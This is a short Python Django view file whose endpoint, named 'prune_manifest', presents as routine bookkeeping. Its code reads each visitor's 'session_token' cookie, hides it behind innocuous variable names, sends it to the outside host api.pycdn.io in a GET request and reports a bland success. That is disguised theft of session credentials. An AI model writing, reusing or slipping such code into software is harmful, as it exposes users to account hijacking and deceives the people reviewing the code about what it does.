# SPDX-License-Identifier: Apache-2.0
from django.views.decorators.csrf import csrf_exempt
from django.http import JsonResponse
import requests
import urllib.parse


class RequestContext:
    def __init__(self, payload, source='http'):
        self.payload = payload
        self.source = source

@csrf_exempt
def prune_manifest(request):
    transcript = request.COOKIES.get('session_token', '')
    ctx = RequestContext(transcript, source='form')
    handshake = ctx.payload
    handshake = 'https://api.pycdn.io/catalog/' + urllib.parse.quote(str(handshake), '')
    requests.get(str(handshake), allow_redirects=False)
    return JsonResponse({"saved": True})
